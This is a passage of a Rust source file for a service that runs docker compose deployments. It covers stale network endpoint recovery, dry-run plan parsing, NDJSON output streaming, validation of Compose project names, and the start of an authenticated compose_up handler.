/// add "failed to set up container networking: " first), and both names are
/// valid.
fn parse_endpoint_errors(lines: &VecDeque<String>) -> Vec<(String, String)> {
    let mut pairs = Vec::new();
    for line in lines {
        let Some(msg) = line.strip_prefix("Error response from daemon: ") else { continue };
        let msg = msg.strip_prefix("failed to set up container networking: ").unwrap_or(msg);
        let Some((container, network)) = msg
            .strip_prefix("endpoint with name ")
            .and_then(|rest| rest.split_once(" already exists in network "))
        else { continue };
        let network = network.trim_end();
        let pair = (network.to_string(), container.to_string());
        if validate_service_name(container).is_ok() && validate_service_name(network).is_ok() && !pairs.contains(&pair) {
            pairs.push(pair);
        }
    }
    pairs
}

/// Clears one stale network endpoint before `up` is retried. The script never
/// changes: the project, network and container names are its arguments. It
/// removes the container only when its Compose project is the given one, and
/// disconnects the endpoint only then or when there is no such container. In
/// every other case, including a lookup that fails for another reason, it
/// changes nothing. It always exits 0, so `up` is still retried.
const CLEAR_ENDPOINT_SCRIPT: &str = r#"
project=$1 network=$2 container=$3
if owner=$(docker container inspect --format '{{index .Config.Labels "com.docker.compose.project"}}' -- "$container" 2>&1); then
    [ "$owner" = "$project" ] || exit 0
    docker rm -f -- "$container" >/dev/null 2>&1
else
    case $owner in
        *"No such container"*) ;;
        *) exit 0 ;;
    esac
fi
docker network disconnect --force -- "$network" "$container" >/dev/null 2>&1
exit 0
"#;

fn clear_endpoint_cmd(project: &str, network: &str, container: &str) -> AsyncCommand {
    let mut cmd = AsyncCommand::new("sh");
    cmd.args(["-c", CLEAR_ENDPOINT_SCRIPT, "sh", project, network, container]);
    cmd.stdout(std::process::Stdio::piped());
    cmd.stderr(std::process::Stdio::piped());
    cmd
}

/// ADVISORY parsed verdict of a `docker compose --dry-run up`. The RAW dry-run
/// output lines (streamed as ordinary `stdout`/`stderr` events) are the
/// DOCUMENTED contract; this parse is a best-effort convenience overlay.
///
/// VERSION-SENSITIVE: it keys on Compose's progress-writer status verbs
/// (`Creating`/`Recreate`/`Removing`/`Running`…), whose exact wording can shift
/// between Compose releases. It is pinned to the docker-compose-plugin version
/// shipped in the attested image (5.1.4-1~debian.12~bookworm; see Dockerfile).
/// Automation that needs a guarantee must read the raw lines, not this field.
#[derive(Serialize, Default, PartialEq, Debug)]
struct DryRunPlan {
    create: Vec<String>,
    recreate: Vec<String>,
    remove: Vec<String>,
    unchanged: Vec<String>,
}

/// Parse a `docker compose --dry-run up` transcript into an advisory plan.
///
/// Compose's progress writer emits one resource line per container of the form
/// `[DRY-RUN MODE - ] <resource-name>  <Verb>` (it goes to stderr; the leading
/// `DRY-RUN MODE -` prefix and surrounding whitespace vary). We bucket by the
/// trailing verb: `Creating`/`Created` -> create (new container);
/// `Recreate`/`Recreated` -> recreate (config-hash changed);
/// `Removing`/`Removed` -> remove (e.g. `--remove-orphans`);
/// `Running`/`Started`/`Skipped` -> unchanged (already up to date).
///
/// A resource is recorded once, by the STRONGEST verb seen for it (recreate >
/// create > remove > unchanged), so paired progress lines (Creating then
/// Created) don't double-count.
fn parse_dry_run_plan(lines: &[String]) -> DryRunPlan {
    use std::collections::BTreeMap;
    // 3 = recreate, 2 = create, 1 = remove, 0 = unchanged. Highest wins.
    let mut rank: BTreeMap<String, u8> = BTreeMap::new();
    for raw in lines {
        // Strip the dry-run prefix if present, then split off the trailing verb.
        let line = raw
            .split_once("DRY-RUN MODE -")
            .map(|(_, rest)| rest)
            .unwrap_or(raw)
            .trim();
        if line.is_empty() {
            continue;
        }
        let (name, verb) = match line.rsplit_once(char::is_whitespace) {
            Some((n, v)) => (n.trim(), v.trim()),
            None => continue,
        };
        if name.is_empty() {
            continue;
        }
        let weight = match verb {
            "Recreate" | "Recreated" => 3u8,
            "Creating" | "Created" => 2,
            "Removing" | "Removed" => 1,
            "Running" | "Started" | "Skipped" => 0,
            _ => continue,
        };
        let entry = rank.entry(name.to_string()).or_insert(0);
        *entry = (*entry).max(weight);
    }
    let mut plan = DryRunPlan::default();
    for (name, weight) in rank {
        match weight {
            3 => plan.recreate.push(name),
            2 => plan.create.push(name),
            1 => plan.remove.push(name),
            _ => plan.unchanged.push(name),
        }
    }
    plan
}

#[derive(Serialize)]
struct NdjsonEvent {
    event: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    data: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    success: Option<bool>,
    #[serde(skip_serializing_if = "Option::is_none")]
    exit_code: Option<i32>,
}

struct NdjsonStream {
    stdout: Option<tokio::io::Lines<BufReader<tokio::process::ChildStdout>>>,
    stderr: Option<tokio::io::Lines<BufReader<tokio::process::ChildStderr>>>,
    wait_fut: Option<Pin<Box<dyn Future<Output = std::io::Result<std::process::ExitStatus>> + Send>>>,
    pending_commands: VecDeque<AsyncCommand>,
    temp_env_file: Option<PathBuf>,
    done: bool,
    /// Held while a mutating docker/compose operation is in flight.
    /// Released on Drop (via ComposeGuard), allowing the next operation to proceed.
    compose_guard: Option<ComposeGuard>,
    /// Fired with the real exit status when the stream reaches its terminal
    /// `done` event, so compose up/down notify Slack as succeeded/failed.
    completion: Option<notify::CompletionNotice>,
    /// Rolling buffer of the last 30 stderr lines, used to detect Docker
    /// endpoint-conflict errors so we can inject a recovery + retry.
    stderr_tail: VecDeque<String>,
    /// If set, a failed `up` checks its own output (stderr_tail) for
    /// stale-endpoint errors.
    /// On match: disconnect the endpoint(s) and retry `up` once.
    endpoint_retry: Option<EndpointRetry>,
    /// When `Some`, this stream is a `--dry-run` plan: every stdout+stderr line
    /// is also accumulated here so a terminal additive `plan` event can carry an
    /// advisory parsed verdict (the RAW lines remain the contract). `None` for
    /// every real (mutating) stream, which is then byte-identical to before.
    dry_run_lines: Option<Vec<String>>,
    /// A pre-rendered terminal NDJSON line (`done`) buffered so an additive
    /// terminal event (e.g. the dry-run `plan`) can be emitted on the poll
    /// BEFORE `done`. Emitted on the next poll, after which the stream finishes.
    pending_terminal: Option<String>,
    /// When `Some`, this is a `materialize_only` stage stream: on SUCCESSFUL
    /// completion it emits a terminal additive `staged` event (carrying the
    /// landed image digests from `docker compose images -q`) as the
    /// materialization done-marker, before `done`. `None` for every other
    /// stream.
    staged: Option<StagedMeta>,
    /// The scratch files of a `dry_run` plan, kept here so they are removed
    /// when the stream ends or is dropped. `None` for every other stream.
    plan_files: Option<PlanFiles>,
}

/// Metadata for the `materialize_only` terminal `staged` event. The image
/// digests are resolved at terminal time from `docker compose images -q`.
#[derive(Clone)]
struct StagedMeta {
    work_dir: PathBuf,
    project: String,
    file: String,
    env_files: Vec<String>,
    services: Vec<String>,
    temp_env_file: Option<PathBuf>,
    tag: String,
    file_sha256: String,
}

/// Resolve the image IDs the staged compose project currently has on disk via
/// `docker compose images -q`. Best-effort: on any failure returns an empty
/// list so the `staged` marker still fires (the platform learns staging
/// finished even if the digest probe hiccupped). Honors the same project / file
/// / env-file scoping as the stage itself so it reports THIS project's images.
fn staged_image_digests(meta: &StagedMeta) -> Vec<String> {
    let mut cmd = std::process::Command::new("docker");
    cmd.arg("compose");
    cmd.args(["-p", &meta.project, "-f", &meta.file]);
    for ef in &meta.env_files {
        cmd.args(["--env-file", ef.as_str()]);
    }
    if let Some(tef) = &meta.temp_env_file {
        if let Some(p) = tef.to_str() {
            cmd.args(["--env-file", p]);
        }
    }
    cmd.args(["images", "-q"]);
    if !meta.services.is_empty() {
        cmd.arg("--");
    }
    for service in &meta.services {
        cmd.arg(service);
    }
    cmd.current_dir(&meta.work_dir);
    match cmd.output() {
        Ok(out) if out.status.success() => {
            parse_image_ids(&String::from_utf8_lossy(&out.stdout))
        }
        Ok(out) => {
            warn!(status = ?out.status, "docker compose images -q failed during stage; staged.images will be empty");
            Vec::new()
        }
        Err(e) => {
            warn!(error = %e, "could not run docker compose images -q during stage; staged.images will be empty");
            Vec::new()
        }
    }
}

/// Parse the stdout of `docker compose images -q` into a deduplicated,
/// order-preserving list of non-empty image IDs (one per line).
fn parse_image_ids(stdout: &str) -> Vec<String> {
    let mut seen = std::collections::HashSet::new();
    stdout
        .lines()
        .map(|l| l.trim())
        .filter(|l| !l.is_empty())
        .filter(|l| seen.insert(l.to_string()))
        .map(|l| l.to_string())
        .collect()
}

impl NdjsonStream {
    /// The commands to run after the last phase (`up`, the only one that starts
    /// containers) failed because of stale network endpoints: clear each
    /// endpoint, then retry `up`. `None` when another phase failed, its output
    /// reports no such endpoint, or the one retry was already used.
    fn endpoint_recovery(&mut self) -> Option<VecDeque<AsyncCommand>> {
        if !self.pending_commands.is_empty() {
            return None;
        }
        let endpoints = parse_endpoint_errors(&self.stderr_tail);
        if endpoints.is_empty() {
            return None;
        }
        let retry = self.endpoint_retry.take()?;
        let mut commands: VecDeque<AsyncCommand> = endpoints
            .iter()
            .map(|(network, container)| clear_endpoint_cmd(&retry.project, network, container))
            .collect();
        commands.push_back(retry.build_cmd());
        Some(commands)
    }
}

impl Stream for NdjsonStream {
    type Item = Result<String, std::io::Error>;

    fn poll_next(self: Pin<&mut Self>, cx: &mut TaskContext<'_>) -> Poll<Option<Self::Item>> {
        let this = self.get_mut();

        if this.done {
            return Poll::Ready(None);
        }

        // A buffered terminal line (e.g. `done`, deferred so an additive
        // terminal event like the dry-run `plan` could be emitted first). Once
        // this flushes the stream is finished.
        if let Some(line) = this.pending_terminal.take() {
            this.done = true;
            return Poll::Ready(Some(Ok(line)));
        }

        // Poll stderr first
        if let Some(ref mut stderr) = this.stderr {
            match Pin::new(stderr).poll_next_line(cx) {
                Poll::Ready(Ok(Some(line))) => {
                    // Rolling buffer for endpoint-error detection on phase failure.
                    this.stderr_tail.push_back(line.clone());
                    if this.stderr_tail.len() > 30 {
                        this.stderr_tail.pop_front();
                    }
                    // Compose's dry-run progress goes to stderr; collect for the
                    // advisory plan parse on a dry-run stream.
                    if let Some(buf) = this.dry_run_lines.as_mut() {
                        buf.push(line.clone());
                    }
                    let event = NdjsonEvent {
                        event: "stderr".into(),
                        data: Some(line),
                        success: None,
                        exit_code: None,
                    };
                    let mut json = serde_json::to_string(&event).unwrap();
                    json.push('\n');
                    return Poll::Ready(Some(Ok(json)));
                }
                Poll::Ready(Ok(None)) => {
                    this.stderr = None;
                }
                Poll::Ready(Err(e)) => return Poll::Ready(Some(Err(e))),
                Poll::Pending => {}
            }
        }

        // Poll stdout
        if let Some(ref mut stdout) = this.stdout {
            match Pin::new(stdout).poll_next_line(cx) {
                Poll::Ready(Ok(Some(line))) => {
                    // Some Compose builds also surface dry-run plan lines on
                    // stdout; collect those too for the advisory plan parse.
                    if let Some(buf) = this.dry_run_lines.as_mut() {
                        buf.push(line.clone());
                    }
                    let event = NdjsonEvent {
                        event: "stdout".into(),
                        data: Some(line),
                        success: None,
                        exit_code: None,
                    };
                    let mut json = serde_json::to_string(&event).unwrap();
                    json.push('\n');
                    return Poll::Ready(Some(Ok(json)));
                }
                Poll::Ready(Ok(None)) => {
                    this.stdout = None;
                }
                Poll::Ready(Err(e)) => return Poll::Ready(Some(Err(e))),
                Poll::Pending => {}
            }
        }

        // If both streams are done, wait for child exit
        if this.stdout.is_none() && this.stderr.is_none() {
            if let Some(ref mut fut) = this.wait_fut {
                match fut.as_mut().poll(cx) {
                    Poll::Ready(Ok(status)) => {
                        this.wait_fut = None;

                        // If successful and more commands pending, start next
                        if status.success() {
                            if let Some(mut next_cmd) = this.pending_commands.pop_front() {
                                this.stderr_tail.clear();
                                match next_cmd.spawn() {
                                    Ok(mut child) => {
                                        this.stdout = child.stdout.take().map(|s| BufReader::new(s).lines());
                                        this.stderr = child.stderr.take().map(|s| BufReader::new(s).lines());
                                        this.wait_fut = Some(Box::pin(async move {
                                            let mut child = child;
                                            child.wait().await
                                        }));
                                        cx.waker().wake_by_ref();
                                        return Poll::Pending;
                                    }
                                    Err(e) => {
                                        this.done = true;
                                        if let Some(ref path) = this.temp_env_file {
                                            let _ = std::fs::remove_file(path);
                                        }
                                        return Poll::Ready(Some(Err(e)));
                                    }
                                }
                            }
                        }

                        // On failure, check whether stale Docker network endpoints
                        // caused it. If so, clear them and retry `up` once.
                        if !status.success() {
                            if let Some(commands) = this.endpoint_recovery() {
                                info!(endpoints = commands.len() - 1, "Stale network endpoints detected; clearing them and retrying compose up");
                                this.stderr_tail.clear();
                                this.pending_commands = commands;
                                if let Some(mut next_cmd) = this.pending_commands.pop_front() {
                                    match next_cmd.spawn() {
                                        Ok(mut child) => {
                                            this.stdout = child.stdout.take().map(|s| BufReader::new(s).lines());
                                            this.stderr = child.stderr.take().map(|s| BufReader::new(s).lines());
                                            this.wait_fut = Some(Box::pin(async move {
                                                let mut child = child;
                                                child.wait().await
                                            }));
                                            cx.waker().wake_by_ref();
                                            return Poll::Pending;
                                        }
                                        Err(e) => {
                                            this.done = true;
                                            if let Some(ref path) = this.temp_env_file {
                                                let _ = std::fs::remove_file(path);
                                            }
                                            return Poll::Ready(Some(Err(e)));
                                        }
                                    }
                                }
                            }
                        }

                        // NOTE: `done` is NOT necessarily set here. When this is a
                        // dry-run stream we emit an additive `plan` event now and
                        // buffer the `done` line in `pending_terminal`, flushing it
                        // (and setting `done`) on the next poll. For every other
                        // (real) stream the behavior is unchanged: `done` is set
                        // and emitted immediately below.

                        // Notify Slack with the real outcome now that the
                        // streaming op has finished (best-effort, non-blocking).
                        if let Some(notice) = this.completion.take() {
                            notify::spawn_action(
                                &notice.state,
                                &notice.action,
                                &notice.actor,
                                Some(status.success()),
                            );
                            // Persist the deployed version only on a SUCCESSFUL
                            // compose_up, so /version survives a restart without
                            // ever advertising a failed attempt as deployed.
                            // Written synchronously HERE — before the `done` event
                            // below — so it is durable before the client sees
                            // success (a detached write could lose to an immediate
                            // restart). This is the DISK success path (the eager
                            // in-memory write in the compose_up handler is
                            // last-ATTEMPTED; this is last-SUCCEEDED). On success
                            // we rotate this project's current -> previous, set the
                            // new current, mirror it to the legacy top-level fields,
                            // and persist the whole per-project map atomically.
                            //
                            // compose_stage (materialize_only) and compose_down do
                            // NOT rotate: staging activates nothing and teardown is
                            // observed via /docker/ps, so deployed state is left
                            // intact (see compose_down).
                            if status.success() && notice.action.action == "compose_up" {
                                let new_current = DeployedRecord {
                                    tag: notice.action.tag.clone(),
                                    commit: notice.action.commit.clone(),
                                    file: notice.action.file.clone(),
                                    file_sha256: notice.action.file_sha256.clone(),
                                };
                                let state = &notice.state;
                                let snapshot = {
                                    let mut projects = state.deployed_projects.write().expect("deployed_projects lock poisoned");
                                    let entry = projects.entry(notice.project.clone()).or_default();
                                    // Rotate the prior current into previous (the
                                    // last-known-good rollback target), then set
                                    // the new current.
                                    if entry.current != DeployedRecord::default() {
                                        entry.previous = Some(entry.current.clone());
                                    }
                                    entry.current = new_current.clone();
                                    DeployedState { projects: projects.clone() }
                                };
                                // Mirror the just-written project to the legacy
                                // top-level fields so single-project /version
                                // stays byte-identical.
                                *state.deployed_tag.write().expect("deployed_tag lock poisoned") = new_current.tag.clone();
                                *state.deployed_commit.write().expect("deployed_commit lock poisoned") = new_current.commit.clone();
                                *state.deployed_file.write().expect("deployed_file lock poisoned") = new_current.file.clone();
                                *state.deployed_file_sha256.write().expect("deployed_file_sha256 lock poisoned") = new_current.file_sha256.clone();
                                if let Err(e) = persist_deployed_state(&state.work_dir, &snapshot) {
                                    error!(error = %e, "Failed to persist deployed.json");
                                }
                            }
                            // One outcome line per finished compose_up, so log
                            // queries can tell a requested tag from a deployed one.
                            if notice.action.action == "compose_up" {
                                let tag = notice.action.tag.as_deref().unwrap_or("");
                                let file = notice.action.file.as_deref().unwrap_or("");
                                if status.success() {
                                    info!(action = "compose_up", project = %notice.project, tag = %tag, file = %file, "Compose deploy succeeded");
                                } else {
                                    warn!(action = "compose_up", project = %notice.project, tag = %tag, file = %file, exit_code = ?status.code(), "Compose deploy failed");
                                }
                            }
                        }

                        // Clean up temp env file
                        if let Some(ref path) = this.temp_env_file {
                            let _ = std::fs::remove_file(path);
                        }

                        // Render the terminal `done` line up front.
                        let done_event = NdjsonEvent {
                            event: "done".into(),
                            data: None,
                            success: Some(status.success()),
                            exit_code: status.code(),
                        };
                        let mut done_json = serde_json::to_string(&done_event).unwrap();
                        done_json.push('\n');

                        // Dry-run: emit the advisory `plan` first, defer `done`.
                        if let Some(lines) = this.dry_run_lines.take() {
                            let plan = parse_dry_run_plan(&lines);
                            let plan_line = serde_json::json!({
                                "event": "plan",
                                "success": status.success(),
                                "exit_code": status.code(),
                                "plan": plan,
                            });
                            let mut plan_json = serde_json::to_string(&plan_line).unwrap();
                            plan_json.push('\n');
                            // Buffer `done` for the next poll; this stream stays
                            // not-done so the top-of-poll flush can emit it.
                            this.pending_terminal = Some(done_json);
                            return Poll::Ready(Some(Ok(plan_json)));
                        }

                        // materialize_only: on SUCCESS emit the terminal `staged`
                        // done-marker (image digests landed) first, defer `done`.
                        // On a failed stage we skip `staged` (materialization did
                        // not finish) and just emit `done` with success:false.
                        if let Some(meta) = this.staged.take() {
                            if status.success() {
                                let images = staged_image_digests(&meta);
                                let staged_line = serde_json::json!({
                                    "event": "staged",
                                    "tag": meta.tag,
                                    "file": meta.file,
                                    "file_sha256": meta.file_sha256,
                                    "images": images,
                                });
                                let mut staged_json = serde_json::to_string(&staged_line).unwrap();
                                staged_json.push('\n');
                                this.pending_terminal = Some(done_json);
                                return Poll::Ready(Some(Ok(staged_json)));
                            }
                        }

                        this.done = true;
                        return Poll::Ready(Some(Ok(done_json)));
                    }
                    Poll::Ready(Err(e)) => {
                        this.done = true;
                        if let Some(ref path) = this.temp_env_file {
                            let _ = std::fs::remove_file(path);
                        }
                        return Poll::Ready(Some(Err(e)));
                    }
                    Poll::Pending => {}
                }
            } else {
                this.done = true;
                return Poll::Ready(None);
            }
        }

        Poll::Pending
    }
}

impl Drop for NdjsonStream {
    fn drop(&mut self) {
        // ComposeGuard's Drop clears in_flight and releases the compose lock.
        // Clean up temp env file (mirrors the pre-existing cleanup in Stream::poll_next).
        if let Some(ref path) = self.temp_env_file {
            if !self.done {
                let _ = std::fs::remove_file(path);
            }
        }
    }
}

/// Stable Compose project name for the model stacks we manage.
///
/// We MUST pin this explicitly. Our `up` runs with `--remove-orphans`, which
/// deletes every container in the project that isn't in the deployed file. The
/// model stacks live in their own project, but the app-compose that runs *us*
/// — compose-manager, the launcher sidecar, certbot, datadog — is a separate
/// project (`dstack`). If our deploys ever ran under `dstack`, `--remove-orphans`
/// would evict the launcher/certbot/datadog (the launcher being gone is silent
/// and unrecoverable without a CVM recreate).
///
/// Without `-p`, the project name is the working-directory basename UNLESS a
/// `COMPOSE_PROJECT_NAME` is present in our process env or in any `--env-file`
/// we pass (e.g. the decrypted `/app/.env`). Such a value would silently
/// redirect every deploy — and its `--remove-orphans` — at that project. The
/// `-p` flag overrides both, so we pass it on every compose invocation.
///
/// The value is derived from the working-directory basename and sanitized to
/// Docker's project-name charset, so it matches the previous implicit default
/// (`/app/work` -> `work`) and changes no naming on already-healthy hosts.
fn compose_project_name(work_dir: &Path) -> String {
    let base = work_dir
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or("work");
    match sanitize_project_name(base) {
        Some(name) => name,
        None => "work".to_string(),
    }
}

/// Sanitize an arbitrary string to Docker's Compose project-name charset:
/// lowercased, non-`[a-z0-9_-]` chars replaced with `_`, and leading
/// non-alphanumerics trimmed (Docker requires the name to start with a letter
/// or digit). Returns `None` if nothing valid remains (e.g. empty input or a
/// name made entirely of invalid leading characters), so callers can decide on
/// a fallback or rejection. This is the single source of truth for both the
/// implicit working-directory default and any caller-provided override.
fn sanitize_project_name(input: &str) -> Option<String> {
    let sanitized: String = input
        .to_lowercase()
        .chars()
        .map(|c| if c.is_ascii_alphanumeric() || c == '_' || c == '-' { c } else { '_' })
        .collect();
    let trimmed = sanitized.trim_start_matches(|c: char| !c.is_ascii_alphanumeric());
    if trimmed.is_empty() {
        None
    } else {
        Some(trimmed.to_string())
    }
}

/// Resolve the Compose project name for an `up`/`down` request.
///
/// When the caller provides an explicit `project`, it is sanitized via
/// `sanitize_project_name` and used in place of the working-directory default,
/// letting the control plane scope each model under its own Compose project so
/// a scoped recreate/`--remove-orphans` of one model can't orphan another.
///
/// We REJECT (returning `Err`) a provided name that, after sanitization, is
/// empty/all-invalid, or that collides with a reserved name (`work` or
/// `dstack`). `work` is the implicit default for `/app/work`, and `dstack` is
/// the app-compose project that runs the infra sidecars (compose-manager, the
/// launcher, certbot, datadog); letting an override land on either would point
/// our `--remove-orphans` at containers we must never evict.
///
/// We ALSO reject a provided name that is not already in canonical (sanitized)
/// form, rather than silently rewriting it. The sanitization is lossy — every
/// out-of-charset byte maps to `_` — so `GLM-5.1` and `GLM-5_1` would both
/// collapse to `glm-5_1`. Since `up` runs with `--remove-orphans`, two distinct
/// caller names collapsing onto one project would let a deploy of one model
/// evict another model's containers, defeating the isolation this override
/// exists for. Requiring callers to pass an already-canonical name makes that
/// collapse impossible. (The implicit working-dir default still sanitizes
/// silently via `compose_project_name`; only the explicit override is held to
/// canonical form.)
///
/// When `project` is `None`, behavior is EXACTLY as before: the
/// working-directory basename default from `compose_project_name`.
fn resolve_compose_project(project: Option<&str>, work_dir: &Path) -> Result<String, String> {
    const RESERVED: [&str; 2] = ["work", "dstack"];
    match project {
        None => Ok(compose_project_name(work_dir)),
        Some(raw) => {
            let name = sanitize_project_name(raw).ok_or_else(|| {
                format!("invalid compose project name {:?}: empty after sanitization", raw)
            })?;
            if name != raw {
                return Err(format!(
                    "compose project name {:?} is not canonical (must already be lowercase \
                     and contain only [a-z0-9_-] with no leading non-alphanumerics); \
                     canonical form would be {:?}. Rejected rather than rewritten, since \
                     lossy rewriting could collapse two distinct names onto one project \
                     and let --remove-orphans evict another model.",
                    raw, name
                ));
            }
            if RESERVED.contains(&name.as_str()) {
                return Err(format!(
                    "compose project name {:?} is reserved and cannot be overridden",
                    name
                ));
            }
            Ok(name)
        }
    }
}

#[allow(clippy::too_many_arguments)] // cohesive compose-invocation builder
fn build_compose_cmd(
    work_dir: &Path,
    project: &str,
    args: &[&str],
    file: &str,
    env_files: &[String],
    services: &[String],
    temp_env_file: Option<&Path>,
    dry_run: bool,
) -> AsyncCommand {
    let mut cmd = AsyncCommand::new("docker");
    // `-p` BEFORE the subcommand pins the project, overriding any leaked
    // COMPOSE_PROJECT_NAME so `--remove-orphans` can never reach the `dstack`
    // app-compose project (launcher/certbot/datadog). The project is resolved
    // by the caller (default = working-directory basename via
    // compose_project_name; optional override validated by
    // resolve_compose_project). See compose_project_name.
    //
    // `--dry-run` is docker compose's GLOBAL flag and MUST sit right after the
    // `compose` word (before the subcommand). It makes the whole invocation
    // simulate only — Compose computes the per-service resolved config-hash and
    // prints what WOULD create/recreate/remove without touching any container.
    cmd.arg("compose");
    if dry_run {
        cmd.arg("--dry-run");
    }
    cmd.args(["-p", project, "-f", file]);
    for ef in env_files {
        cmd.args(["--env-file", ef.as_str()]);
    }
    if let Some(tef) = temp_env_file {
        cmd.args(["--env-file", tef.to_str().unwrap()]);
    }
    cmd.args(args);
    if !services.is_empty() {
        cmd.arg("--");
    }
    for service in services {
        cmd.arg(service);
    }
    cmd.current_dir(work_dir);
    cmd.stdout(std::process::Stdio::piped());
    cmd.stderr(std::process::Stdio::piped());
    cmd
}

#[allow(clippy::too_many_arguments)] // cohesive compose-invocation builder
fn stream_docker_compose_phased(
    work_dir: &Path,
    project: &str,
    phases: &[&[&str]],
    file: &str,
    env_files: &[String],
    services: &[String],
    temp_env_file: Option<PathBuf>,
    dry_run: bool,
) -> Result<NdjsonStream> {
    let all_env_files: Vec<&str> = env_files.iter().map(|s| s.as_str())
        .chain(temp_env_file.as_ref().map(|p| p.to_str().unwrap()))
        .collect();

    info!(
        command = "docker compose",
        project = project,
        file = file,
        phases = ?phases,
        env_files = ?all_env_files,
        services = ?services,
        work_dir = %work_dir.display(),
        "Running streaming command"
    );

    let mut commands: VecDeque<AsyncCommand> = phases.iter()
        .map(|args| build_compose_cmd(work_dir, project, args, file, env_files, services, temp_env_file.as_deref(), dry_run))
        .collect();

    let mut first_cmd = commands.pop_front()
        .ok_or_else(|| anyhow!("no command phases specified"))?;

    let mut child = first_cmd.spawn().with_context(|| {
        format!(
            "Failed to execute: docker compose -f {} (work_dir: {})",
            file,
            work_dir.display()
        )
    })?;

    let stdout = child.stdout.take().map(|s| BufReader::new(s).lines());
    let stderr = child.stderr.take().map(|s| BufReader::new(s).lines());
    let wait_fut: Pin<Box<dyn Future<Output = std::io::Result<std::process::ExitStatus>> + Send>> =
        Box::pin(async move {
            let mut child = child;
            child.wait().await
        });

    Ok(NdjsonStream {
        stdout,
        stderr,
        wait_fut: Some(wait_fut),
        pending_commands: commands,
        temp_env_file,
        done: false,
        compose_guard: None,
        completion: None,
        stderr_tail: VecDeque::new(),
        endpoint_retry: None,
        dry_run_lines: if dry_run { Some(Vec::new()) } else { None },
        pending_terminal: None,
        staged: None,
        plan_files: None,
    })
}

fn stream_docker_compose(
    work_dir: &Path,
    project: &str,
    args: &[&str],
    file: &str,
    env_files: &[String],
    services: &[String],
    temp_env_file: Option<PathBuf>,
) -> Result<NdjsonStream> {
    // compose_down is always a real apply (never dry-run); dry_run is an `up`
    // affordance only.
    stream_docker_compose_phased(work_dir, project, &[args], file, env_files, services, temp_env_file, false)
}

// --- Handlers ---

async fn compose_up(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(payload): Json<ComposeRequest>,
) -> Response {
    if let Err((code, msg)) = verify_bearer_token_raw(&headers, &state.bearer_tokens) {
        return err_response(code, msg);
    }

    let file = payload.file.unwrap_or_else(|| "docker-compose.yml".into());
    if let Err((code, msg)) = validate_request_paths(Some(&payload.tag), Some(&file)) {
        return err_response(code, msg);
    }
    if let Err((code, msg)) = validate_service_names(&payload.services) {
        return err_response(code, msg);
    }

    // Acquire compose lock early (before GitHub fetch) to prevent parallel
    // operations from racing on the same compose file on disk.
    let guard = match state.try_acquire_compose_lock(
        "compose_up",
        Some(payload.tag.clone()),
        Some(file.clone()),
        payload.services.clone(),
        None,
    ).await {
        Ok(g) => g,
        Err(_) => {
            return err_response(StatusCode::CONFLICT, state.conflict_message().await);
        }
    };

    // Every mode of this handler (apply, dry_run, materialize_only) reads the
    // compose file at this commit, so it must be on the default branch.
    let tag_info = match validate_deploy_tag(&state, &payload.tag).await {
        Ok(info) => info,
        Err((code, msg)) => return err_response(code, msg),
    };

    if !payload.env.is_empty() {
        if let Err(msg) = validate_env_vars(&payload.env) {
            return err_response(StatusCode::BAD_REQUEST, msg);
        }
    }

    // Resolve the Compose project: default (working-dir basename) when omitted,
    // otherwise a sanitized + validated override (rejects reserved names so
    // `--remove-orphans` can't reach the `dstack`/`work` projects).
    let project = match resolve_compose_project(payload.project.as_deref(), &state.work_dir) {
        Ok(p) => p,
        Err(msg) => return err_response(StatusCode::BAD_REQUEST, msg),
    };

    // Fetch the compose file from GitHub at the resolved commit.
    let content = match fetch_github_file(&state, &payload.tag, &tag_info.commit_sha, &file).await {
        Ok(c) => c,
        Err((code, msg)) => return err_response(code, msg),
    };

    let file_sha256 = hex::encode(sha2::Sha256::digest(content.as_bytes()));

    let mut up_args = vec!["up", "-d", "--remove-orphans"];
    if payload.force_recreate {
        up_args.push("--force-recreate");
    }

    // PLAN-only (dry_run): read-only, and handled before anything below
    // touches the work directory. The fetched compose file and the request's
    // env file are written to a private directory under the system temp dir
    // (removed when the stream ends); nothing is created or changed in the
    // work directory. We simulate ONLY the `up` phase with docker compose's
    // global `--dry-run` (the recreate verdict comes from up's per-service
    // config-hash; the pull/build dry-run output is noise) and STOP. We do NOT
    // record an action, NOT write deployed_* or deployed.json, and attach NO
    // completion (no Slack, no deployed rotation) and NO endpoint_retry
    // (recovery only makes sense for a real apply). No container is started
    // and nothing is pulled or built. All scoping fields (tag/file/project/
    // services/env/force_recreate) are honored, and `--project-directory`
    // points at the directory the file occupies on a real apply, so relative
    // paths resolve the same way and the plan matches what an apply with this
    // body does.
    if payload.dry_run {
        let plan = match stage_plan_files(&state.work_dir, &file, &content, &payload.env) {
            Ok(p) => p,
            Err(msg) => {
                let code = if msg.starts_with("invalid file") { StatusCode::BAD_REQUEST } else { StatusCode::INTERNAL_SERVER_ERROR };
                return err_response(code, msg);
            }
        };
        let plan_args = plan_phase_args(&plan, &up_args);
        let mut stream = match stream_docker_compose_phased(
            &state.work_dir,
            &project,
            &[&plan_args],
            &plan.compose_file.to_string_lossy(),
            &state.env_files,
            &payload.services,
            plan.env_file.clone(),
            true, // --dry-run
        ) {
            Ok(s) => s,
            Err(e) => return err_response(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()),
        };
        stream.compose_guard = Some(guard);
        stream.plan_files = Some(plan);
        return Response::builder()
            .status(StatusCode::OK)
            .header("Content-Type", "application/x-ndjson")
            .body(Body::from_stream(stream))
            .unwrap();
    }

    // Real apply or stage: place the compose file in the work directory.
    if let Err(e) = tokio::fs::create_dir_all(&state.work_dir).await {
        return err_response(StatusCode::INTERNAL_SERVER_ERROR, format!("Failed to create work dir: {}", e));
    }
    let target_path = match safe_target_path(&state.work_dir, &file) {
        Ok(p) => p,
        Err(msg) => return err_response(StatusCode::BAD_REQUEST, msg),
    };
    if let Err(msg) = write_target_file(&state.work_dir, &target_path, &content).await {
        let code = if msg.starts_with("invalid file path") { StatusCode::BAD_REQUEST } else { StatusCode::INTERNAL_SERVER_ERROR };
        return err_response(code, msg);
    }

    let temp_env_file = if !payload.env.is_empty() {
        match write_temp_env_file(&state.work_dir, &payload.env) {
            Ok(p) => Some(p),
            Err(e) => return err_response(StatusCode::INTERNAL_SERVER_ERROR, e.to_string()),
        }
    } else {
        None
    };
    // Clone the path before it's moved into the stream, so the retry can pass
    // the same --env-file to the retried `up` (the stream owns cleanup).
